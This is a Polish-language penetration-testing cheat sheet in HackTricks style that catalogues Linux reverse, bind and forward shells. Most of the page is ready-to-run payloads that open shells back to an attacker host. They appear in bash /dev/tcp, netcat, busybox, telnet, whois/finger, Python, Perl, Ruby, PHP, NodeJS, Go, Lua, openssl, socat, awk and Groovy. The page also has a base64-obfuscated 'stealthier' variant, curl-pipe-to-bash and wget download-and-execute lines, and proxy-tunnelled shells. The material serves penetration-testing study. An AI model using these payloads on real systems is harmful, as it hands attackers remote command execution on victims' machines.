# <span class="translation-source-anchor" id="shells---linux"></span>Powłoki — Linux

{{#include ../../banners/hacktricks-training.md}}

Jeśli masz pytania dotyczące którejkolwiek z tych powłok, możesz sprawdzić je w [explainshell](https://explainshell.com/).<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="full-tty"></span>Pełny TTY

**Gdy uzyskasz odwrotną powłokę**[ **przeczytaj tę stronę, aby uzyskać pełny TTY**](full-ttys.md).

Podstawowe ładunki powłoki zwrotnej zebrane poniżej są również opisane w ściągawkach HighOn.Coffee i PayloadsAllTheThings; przed wyborem sprawdź, czy interpreter i narzędzia są dostępne w systemie docelowym.<sup>[[1]](#references)[[4]](#references)</sup>

## Bash | sh

```bash
curl https://reverse-shell.sh/1.1.1.1:3000 | bash
bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0<&196;exec 196<>/dev/tcp/<ATTACKER-IP>/<PORT>; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/<ATTACKER-IP>/<PORT>; while read line 0<&5; do $line 2>&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/10.10.10.10/9091
#after getting the previous shell to get the output to execute
exec >&0
```

Nie zapomnij sprawdzić także innych powłok: sh, ash, bsh, csh, ksh, zsh, pdksh, tcsh i bash.

### <span class="translation-source-anchor" id="symbol-safe-shell"></span>Bezpieczna powłoka symboliczna

```bash
#If you need a more stable connection do:
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'

#Stealthier method
#B64 encode the shell like: echo "bash -c 'bash -i >& /dev/tcp/10.8.4.185/4444 0>&1'" | base64 -w0
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

#### <span class="translation-source-anchor" id="shell-explanation"></span>Objaśnienie powłoki

Poniższe punkty podsumowują udokumentowane zachowanie Bash w trybie interaktywnym i przy przekierowaniach:<sup>[[10]](#references)[[11]](#references)</sup>

1. **`bash -i`**: Ta część polecenia uruchamia interaktywną powłokę Bash (`-i`).
2. **`>&`**: Ta część polecenia jest skróconym zapisem **przekierowania zarówno standardowego wyjścia** (`stdout`) i **standardowego strumienia błędów** (`stderr`) do **tego samego miejsca docelowego**.
3. **`/dev/tcp/<ATTACKER-IP>/<PORT>`**: To specjalny plik, który **reprezentuje połączenie TCP z określonym adresem IP i portem**.
   - **Przekierowując strumienie wyjściowy i błędów do tego pliku**, polecenie efektywnie wysyła wynik interaktywnej sesji powłoki na komputer atakującego.
4. **`0>&1`**: Ta część polecenia **przekierowuje standardowe wejście (`stdin`) do tego samego miejsca docelowego co standardowe wyjście (`stdout`)**.

### <span class="translation-source-anchor" id="create-in-file-and-execute"></span>Utwórz plik i uruchom

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/1<ATTACKER-IP>/<PORT> 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
wget http://<IP attacker>/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

## <span class="translation-source-anchor" id="forward-shell"></span>Powłoka przekazująca

Gdy dostępne jest RCE, ale zaporę, NAT lub filtrowanie ruchu wychodzącego blokuje powłokę zwrotną, powłoka przekazująca przez kanał RCE może zapewnić sesję o ograniczonej interaktywności.<sup>[[12]](#references)</sup>

Polecanym narzędziem do tego celu jest [toboggan](https://github.com/n3rada/toboggan.git), które opakowuje mechanizm wykonywania poleceń w interaktywną sesję.<sup>[[12]](#references)</sup>

Aby użyć toboggan, utwórz moduł Pythona dostosowany do kontekstu RCE systemu docelowego; interfejs modułu wymaga funkcji `execute(command, timeout)`, która zwraca wynik polecenia.<sup>[[12]](#references)</sup> Na przykład moduł o nazwie `nix.py` mógłby mieć następującą strukturę:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Uruchom moduł za pomocą aktualnej składni wiersza poleceń toboggan:<sup>[[12]](#references)</sup>

```shell
toboggan nix.py
```

Spowoduje to uruchomienie sesji interaktywnej. W przypadku wbudowanego backendu Burp Suite użyj `toboggan --request burp_request.xml`; w przypadku backendu opakowującego polecenie użyj `toboggan --exec-wrapper '<command_template>'`.<sup>[[12]](#references)</sup>

Inną możliwością jest implementacja powłoki przekazującej `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[13]](#references)</sup>

Musisz zmodyfikować następujące elementy:<sup>[[13]](#references)</sup>

- Adres URL podatnego hosta
- Prefiks i sufiks ładunku (jeśli występują)
- Sposób wysłania ładunku (nagłówki? dane? dodatkowe informacje?)

Następnie możesz **wysyłać polecenia** lub użyć **polecenia `upgrade`** , aby uzyskać pełny PTY; implementacja odpytuje o wynik w przybliżeniu co 1,3 sekundy.<sup>[[13]](#references)</sup>

## Netcat

```bash
nc -e /bin/sh <ATTACKER-IP> <PORT>
nc <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER-IP> <PORT> >/tmp/f
nc <ATTACKER-IP> <PORT1>| /bin/bash | nc <ATTACKER-IP> <PORT2>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## BusyBox

BusyBox łączy wiele narzędzi w jeden niewielki plik wykonywalny i jest powszechnie używany w małych lub wbudowanych systemach Linux. Jeśli nie ma samodzielnego programu `nc`, sprawdź, czy udostępnia go BusyBox:<sup>[[8]](#references)[[19]](#references)</sup>

```bash
busybox --list-full | grep -E '(^|/)nc$'
busybox nc <ATTACKER-IP> <PORT> -e /bin/sh
busybox nc <ATTACKER-IP> <PORT> -e sh
```

Jeśli `busybox nc` jest dostępne, ale interaktywne uruchamianie działa niestabilnie, dostosuj wzorzec FIFO z sekcji `nc` do tego apletu:<sup>[[2]](#references)[[8]](#references)</sup>

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc <ATTACKER-IP> <PORT> >/tmp/f
```

## gsocket

Zapoznaj się z oficjalnymi instrukcjami wdrożenia na stronie [https://www.gsocket.io/deploy/](https://www.gsocket.io/deploy/).<sup>[[14]](#references)</sup>

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

## Telnet

```bash
telnet <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet <ATTACKER-IP> <PORT> >/tmp/f
telnet <ATTACKER-IP> <PORT> | /bin/bash | telnet <ATTACKER-IP> <PORT>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | telnet <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## Whois

**Atakujący**

```bash
while true; do nc -l <port>; done
```

Użyj tej samej sekwencji wprowadzania Enter/CTRL+D, którą opisano w sekcji Whois.<sup>[[3]](#references)</sup>

**Ofiara**

```bash
export X=Connected; while true; do X=`eval $(whois -h <IP> -p <Port> "Output: $X")`; sleep 1; done
```

## Python

```bash
#Linux
export RHOST="127.0.0.1";export RPORT=12345;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
#IPv6
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

## Perl

```bash
perl -e 'use Socket;$i="<ATTACKER-IP>";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PHP

```php
// Using 'exec' is the most common method, but assumes that the file descriptor will be 3.
// Using this method may lead to instances where the connection reaches out to the listener and then closes.
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

// Using 'proc_open' makes no assumptions about what the file descriptor will be.
// See https://security.stackexchange.com/a/198944 for more information
<?php $sock=fsockopen("10.0.0.1",1234);$proc=proc_open("/bin/sh -i",array(0=>$sock, 1=>$sock, 2=>$sock), $pipes); ?>

<?php exec("/bin/bash -c 'bash -i >/dev/tcp/10.10.14.8/4444 0>&1'"); ?>
```

## Java

```bash
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Ncat

```bash
victim> ncat <ip> <port,eg.443> --ssl  -c  "bash -i 2>&1"
attacker> ncat -l <port,eg.443> --ssl
```

### <span class="translation-source-anchor" id="through-an-explicit-outbound-proxy"></span>Za pośrednictwem jawnie określonego serwera proxy wychodzącego

Jeśli cel może połączyć się z serwerem proxy HTTP `CONNECT` lub SOCKS, ale nie może nawiązać bezpośredniego połączenia TCP z nasłuchującym, użyj **Ncat** w trybie łączenia. Serwer proxy musi zezwalać na tunel do hosta i portu nasłuchującego; `CONNECT` przekazuje bajty dopiero po zestawieniu połączenia, więc zwykła powłoka **nie jest** ruchem HTTP ani nie staje się szyfrowana tylko dlatego, że korzysta z serwera proxy HTTP.<sup>[[20]](#references)[[21]](#references)[[22]](#references)</sup>

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443

# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type http --exec "/bin/sh -i" <ATTACKER_HOST> 443

# Target: use this instead for a SOCKS5 proxy
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type socks5 --exec "/bin/sh -i" <ATTACKER_HOST> 443
```

W przypadku uwierzytelnionego serwera proxy Ncat przyjmuje opcję `--proxy-auth` lub zmienną `NCAT_PROXY_AUTH` (ta druga pozwala uniknąć umieszczania danych uwierzytelniających w argumentach polecenia).<sup>[[23]](#references)</sup> Nazwy hostów docelowych są domyślnie rozwiązywane przez serwer proxy; używaj `--proxy-dns local` tylko wtedy, gdy wymagane jest lokalne rozwiązywanie nazw.<sup>[[23]](#references)</sup> Jeśli serwer proxy wymaga TLS lub protokołów aplikacyjnych wykraczających poza `CONNECT`, użyj odpowiedniego szyfrowanego transportu, zamiast zakładać, że port 443 maskuje zwykłą powłokę; zobacz [tunelowanie i przekierowywanie portów](../tunneling-and-port-forwarding.md), aby dowiedzieć się o transporcie opartym na WebSocket.<sup>[[22]](#references)[[24]](#references)</sup>

## Golang

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","192.168.0.134:8080");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

## Lua

```bash
#Linux
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.0.0.1','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
#Windows & Linux
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## NodeJS

```javascript
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "10.17.26.64", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();


or

require('child_process').exec('nc -e /bin/sh [IPADDR] [PORT]')
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/10.10.14.2/6767 0>&1'")

or

-var x = global.process.mainModule.require
-x('child_process').exec('nc [IPADDR] [PORT] -e /bin/bash')

or

// If you get to the constructor of a function you can define and execute another function inside a string
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()


or

// Abuse this syntax to get a reverse shell
var fs = this.process.binding('fs');
var fs = process.binding('fs');

or

https://gitlab.com/0x4ndr3/blog/blob/master/JSgen/JSgen.py
```

## <span class="translation-source-anchor" id="zsh-built-in-tcp"></span>Zsh (wbudowana obsługa TCP)

```bash
# Requires no external binaries; leverages zsh/net/tcp module
zsh -c 'zmodload zsh/net/tcp; ztcp <ATTACKER-IP> <PORT>; zsh -i <&$REPLY >&$REPLY 2>&$REPLY'
```

## Rustcat (rcat)

[https://github.com/robiot/rustcat](https://github.com/robiot/rustcat) – nowoczesny nasłuchiwacz podobny do netcata, napisany w Rust.<sup>[[5]](#references)</sup>

```bash
# Attacker – interactive listener with history & tab-completion
rcat listen -ib 55600

# Victim – download a Linux release binary and connect back with /bin/bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
  && chmod +x /tmp/rcat \
  && /tmp/rcat connect -s /bin/bash <ATTACKER-IP> 55600
```

Funkcje opisane w dokumentacji projektu obejmują:<sup>[[5]](#references)</sup>
- Historia poleceń i uzupełnianie tekstu klawiszem Tab w trybie interaktywnym
- `-s` służy do wyboru pliku wykonywalnego powłoki używanego przez `connect`

## pwncat-cs

Jeśli masz już **dowolną surową powłokę zwrotną** , ale chcesz użyć nasłuchiwacza, który może skonfigurować wygodniejszą sesję, `pwncat-cs` może obsłużyć połączenie i spróbować utworzyć zdalny PTY.<sup>[[7]](#references)</sup>

```bash
# Attacker - catch a plain reverse shell and auto-upgrade it when possible
python3 -m pip install --user pwncat-cs
pwncat-cs -lp 4444

# Victim - reuse any payload from this page
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'
```

Obsługuje także **szyfrowane** kanały `ssl-bind` i `ssl-connect`, dzięki czemu można połączyć go z ładunkami `ncat --ssl` lub `socat OPENSSL:`, gdy potrzebne jest szyfrowanie transportu.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="revsh-encrypted--pivot-ready"></span>revsh (szyfrowany i gotowy do pivotingu)

`revsh` to niewielki klient/serwer w języku C, który zapewnia pełny TTY przez **szyfrowany tunel Diffiego–Hellmana** i może opcjonalnie podłączyć interfejs **TUN/TAP** do routingu przypominającego VPN w kierunku odwrotnym.<sup>[[6]](#references)</sup>

```bash
# Build after preparing the OpenSSL dependency as described in the repository README
git clone https://github.com/emptymonkey/revsh && cd revsh && make

# Attacker – controller/listener on 443
revsh -c 0.0.0.0:443

# Victim – reverse shell over the encrypted tunnel
./revsh <ATTACKER-IP>:443
```

Przydatne flagi opisane w dokumentacji `revsh` obejmują:<sup>[[6]](#references)</sup>
- `-b`: tryb powłoki nasłuchującej (włącz go po obu stronach)
- `-D [LHOST:]LPORT` lub `-B [RHOST:]RPORT`: dynamiczne przekierowywanie SOCKS 4/4a/5
- `-x`: wyłącza automatyczną konfigurację serwerów proxy, w tym domyślną konfigurację TUN/TAP

Szyfrowany tunel zapobiega przesyłaniu ruchu powłoki jawnym tekstem, ale sam w sobie nie omija zasad sieciowych.<sup>[[6]](#references)</sup>

## OpenSSL

Ta sekcja wykorzystuje polecenia OpenSSL `req`, `s_server` i `s_client` do utworzenia certyfikatu i uruchomienia powłoki przez TLS.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

Atakujący (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port>
```

Ofiara

```bash
#Linux - one-port TLS shell using a named pipe
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s

#If the target needs SNI / hostname validation to blend with a fronted TLS service
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -servername <DOMAIN> -verify_return_error -verify_hostname <DOMAIN> -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s
```

Nadal możesz użyć klasycznego wzorca **dwóch nasłuchujących** , jeśli chcesz rozdzielić kanały wejścia i wyjścia.<sup>[[16]](#references)[[17]](#references)</sup>

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

### <span class="translation-source-anchor" id="bind-shell"></span>Powłoka wiążąca

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Powłoka zwrotna

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## Awk

```bash
awk 'BEGIN {s = "/inet/tcp/0/<IP>/<PORT>"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## Finger

**Atakujący**

```bash
while true; do nc -l 79; done
```

Aby wysłać polecenie, wpisz je, naciśnij Enter, a następnie CTRL+D (aby zatrzymać STDIN).<sup>[[3]](#references)</sup>

**Ofiara**

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

## Gawk

```bash
#!/usr/bin/gawk -f

BEGIN {
        Port    =       8080
        Prompt  =       "bkd> "

        Service = "/inet/tcp/" Port "/0/0"
        while (1) {
                do {
                        printf Prompt |& Service
                        Service |& getline cmd
                        if (cmd) {
                                while ((cmd |& getline) > 0)
                                        print $0 |& Service
                                close(cmd)
                        }
                } while (cmd != "exit")
                close(Service)
        }
}
```

## Xterm

Nastąpi próba połączenia z twoim systemem na porcie 6001.<sup>[[2]](#references)</sup>

```bash
xterm -display 10.0.0.1:1
```

Aby przechwycić odwrotną powłokę, użyj serwera X nasłuchującego na porcie 6001, jak pokazano poniżej.<sup>[[2]](#references)</sup>

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

## Groovy

autorstwa [frohoff](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76). UWAGA: odwrotna powłoka w Javie działa również w Groovy.<sup>[[18]](#references)</sup>

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Ściągawka z odwrotnych powłok: PHP, ASP, Netcat, Bash i Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Ściągawka z odwrotnych powłok](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [3] [Używanie Whois i Finger do uzyskiwania odwrotnych powłok](https://tcm1911.github.io/posts/whois-and-finger-reverse-shell/)
- [4] [PayloadsAllTheThings — ściągawka z odwrotnych powłok](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [rustcat — nowoczesny nasłuchiwacz portów i narzędzie do odwrotnych powłok](https://github.com/robiot/rustcat)
- [6] [revsh — odwrotna powłoka z obsługą terminala, tunelowaniem danych i zaawansowanymi funkcjami pivotowania](https://github.com/emptymonkey/revsh)
- [7] [pwncat (pwncat-cs) — platforma do działań po eksploatacji](https://github.com/calebstewart/pwncat)
- [8] [busybox | GTFOBins](https://gtfobins.org/gtfobins/busybox/)
- [9] [explainshell.com](https://explainshell.com/)
- [10] [Podręcznik Bash: przekierowania](https://www.gnu.org/s/bash/manual/html_node/Redirections.html)
- [11] [Podręcznik Bash: uruchamianie Bash](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [12] [toboggan](https://github.com/n3rada/toboggan)
- [13] [forward-shell](https://github.com/IppSec/forward-shell)
- [14] [Instrukcje wdrażania Global Socket](https://www.gsocket.io/deploy/)
- [15] [openssl-req](https://docs.openssl.org/4.0/man1/openssl-req/)
- [16] [openssl-s_server](https://docs.openssl.org/master/man1/openssl-s_server/)
- [17] [openssl-s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [18] [Odwrotna powłoka w czystym Groovy/Java](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)
- [19] [BusyBox](https://busybox.net/about.html)
- [20] [Przekazywanie połączeń Ncat](https://nmap.org/ncat/guide/ncat-proxy.html)
- [21] [Wykonywanie poleceń Ncat](https://nmap.org/ncat/guide/ncat-exec.html)
- [22] [RFC 9110: CONNECT](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)
- [23] [Przewodnik po Ncat](https://nmap.org/book/ncat-man.html)
- [24] [Plik README wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)

{{#include ../../banners/hacktricks-training.md}}
